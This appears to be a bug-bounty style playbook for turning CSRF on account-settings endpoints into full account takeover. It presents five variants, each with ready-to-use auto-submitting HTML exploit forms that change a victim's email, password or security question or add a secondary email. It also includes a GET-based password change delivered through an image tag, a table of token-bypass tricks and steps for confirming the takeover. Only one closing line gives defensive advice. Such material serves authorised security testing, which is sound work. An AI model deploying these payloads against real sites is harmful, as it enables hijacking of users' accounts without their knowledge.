# CSRF Account Modification to Account Takeover

CSRF on account-modification endpoints (email change, password change, security question setup, secondary email addition) can lead to full ATO when combined with weak or absent CSRF protections and bypassable secondary controls.

Severity: P2 (account takeover via CSRF). Individual variants may reach P1 when immediate account lockout occurs.

---

## Indicators

- Email or password change endpoints accept requests without CSRF token, or with one that can be omitted or bypassed
- Secondary controls presented as CSRF mitigations (reCAPTCHA, email field re-entry) validated only for format, not for ownership or binding to authenticated session
- CSRF token validation conditional on HTTP method — POST enforces it, GET does not
- "Create" and "update" paths for same resource have inconsistent protection
- `current_password` enforced in UI but not on server side
- Confirmation redirect parameters (`redirect_url`) user-controlled

Recon approach: intercept every state-changing account modification request; strip CSRF tokens, change HTTP method, modify or remove secondary validation fields.

---

## Variant 1 — Direct Email Change (reCAPTCHA as Sole Protection)

"Change Email" endpoint has no anti-CSRF token. `g-recaptcha-response` field present but server does not enforce it — empty or omitted value is accepted.

### CSRF PoC

```html
<html>
<body onload="document.forms[0].submit()">
  <form action="https://target.example.com/account/email" method="POST">
    <input type="hidden" name="email" value="attacker+{{random}}@attacker.com">
    <input type="hidden" name="g-recaptcha-response" value="">
  </form>
</body>
</html>
```

### Optional Chaining: Logout-CSRF

1. CSRF-logout victim (clear their session).
2. CSRF-change their email.
3. Attacker logs in with new credentials.

---

## Variant 2 — Password Change with Format-Only Email Validation (No Ownership Check)

Password change form requires `email` field as apparent anti-CSRF measure. Server validates: email is valid format; email doesn't belong to another registered account. Server does NOT validate that email matches authenticated session owner.

### Five Ordered Email Probe Variants

| # | Value | Expected server behaviour |
|---|-------|--------------------------|
| 1 | Attacker's own registered email | Fails — email belongs to existing account |
| 2 | Field removed entirely | Fails — field is required |
| 3 | Empty value (`email=`) | Fails — format validation |
| 4 | Random string (not email format) | Fails — format validation |
| 5 | **Random valid-format email, no account exists** | **Succeeds — ownership not checked** |

### CSRF PoC (Non-Existent Email Bypass)

```html
<html>
<body>
<form action="https://target.example.com/change-password" method="POST">
  <input type="hidden" name="email" value="nonexistent@random.com">
  <input type="hidden" name="new_password" value="hacked123">
  <input type="hidden" name="confirm_password" value="hacked123">
  <input type="submit" value="Click me">
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
```

---

## Variant 3 — Security Q&A Setup: Create vs. Update Endpoint Disparity

Application requires current password confirmation to *update* existing security Q&A. However, endpoint for *creating* security Q&A (first-time setup) does not require current password confirmation. CSRF token on create endpoint bypassable by omitting it.

### Vulnerability Chain

```
CSRF token bypassable (removable)
  + First-time Q&A endpoint requires no current password
  + Forgot password accepts security Q&A as reset factor
= Full Account Takeover without knowing victim's password
```

### Exploit PoC

```html
<html><body>
<script>history.pushState('', '', '/')</script>
<form action="https://target.example.com/myprofile/editLogin" method="POST">
  <input type="hidden" name="question" value="PET" />
  <input type="hidden" name="answer" value="attacker_answer" />
  <input type="hidden" name="answer2" value="attacker_answer" />
  <input type="hidden" name="saveSubmit" value="Save and Continue" />
  <input type="hidden" name="origin" value="loginAccount" />
  <input type="hidden" name="requestor" value="accountSummary" />
  <input type="hidden" name="loginPage" value="false" />
  <input type="hidden" name="securityQAPage" value="true" />
  <input type="submit" value="Submit" />
</form>
</body></html>
```

---

## Variant 4 — POST-to-GET Method Downgrade + `current_password` Parameter Removal

Two independent bugs chained:
1. CSRF token bypass via HTTP method conversion (POST → GET): server validates CSRF token only when method is POST
2. Password confirmation bypass via parameter removal: removing `current_password` causes server to skip validation

### Combined ATO Attack

```
GET /changepassword?new_password=attacker&confirm_password=attacker HTTP/1.1
```

Deliver as `<img src>` → victim's browser sends GET request with session cookie → password changed → full ATO.

### CSRF Token Bypass Techniques Reference

| Bypass | Description |
|--------|-------------|
| Remove token entirely | Server only checks format when present |
| Send empty token (`anti_csrf=`) | Some servers accept empty string |
| Reuse previously issued token | Tokens not one-time use |
| Convert POST to GET | Method-conditional token validation |

---

## Variant 5 — Secondary Email Addition with Business-Logic CSRF Bypass + Open Redirect Notification Suppression

Application's secondary email confirmation flow skips CSRF token validation for email addresses previously added as secondary emails on any account. Combined with open redirect in `redirect_url`, attacker silently adds their email as secondary email.

### Step 1 — Prime Attacker Email

Add `attacker@test.com` as secondary email on attacker's own test account, confirm it, then remove it. Registers email in system.

### Step 2 — CSRF Page

```html
<html>
<body onload="document.forms[0].submit()">
  <form action="https://target.example.com/account/settings/email" method="POST">
    <input type="hidden" name="secondary_email" value="attacker@test.com">
  </form>
</body>
</html>
```

Request succeeds without CSRF tokens because `attacker@test.com` was previously added.

### Step 3 — Modify redirect_url

Attacker receives confirmation link:
```
https://target.example.com/account/addEmail?email_ref=A3Ig_xxx&st=2E67C2F5B0AF&redirect_url=email_settings
```

Change `redirect_url` to suppress notification:
```
https://target.example.com/account/addEmail?email_ref=A3Ig_xxx&st=2E67C2F5B0AF&redirect_url=home
```

When victim clicks modified link while logged in, attacker's email is silently added as secondary email.

---

## Validation

### Confirming ATO Post-Exploit

| Variant | Confirmation step |
|---------|------------------|
| 1 (email change) | Use "Forgot Password" for attacker-controlled email; receive and use reset link |
| 2 (password change, email bypass) | Log in directly with new password set in PoC |
| 3 (security Q&A) | Use "Forgot Password" → answer attacker-controlled security question → reset password |
| 4 (method downgrade) | Log in directly with new password set via GET request |
| 5 (secondary email) | Use "Forgot Password" with attacker's now-secondary email |

---

## Key Takeaways

1. **reCAPTCHA is not CSRF defence.** Empty or missing `g-recaptcha-response` frequently accepted.
2. **Mandatory form fields may only be format-validated.** Test all five variants (own email, removed, empty, bad format, random valid-format) in sequence.
3. **Create vs. Update endpoint parity.** When "update" path requires password confirmation, always look for corresponding "create" path that skips it.
4. **CSRF token validation is often method-conditional.** POST validates token; GET ignores it. Always test method conversion. Combine with `current_password` removal.
5. **Business-logic CSRF bypasses exist independent of token presence.** Application state can cause CSRF enforcement to be selectively skipped.
6. **Open redirects enable notification suppression.**
7. Invalidate all sessions upon email or password change; do not expose user-controlled redirect parameters in confirmation URLs.
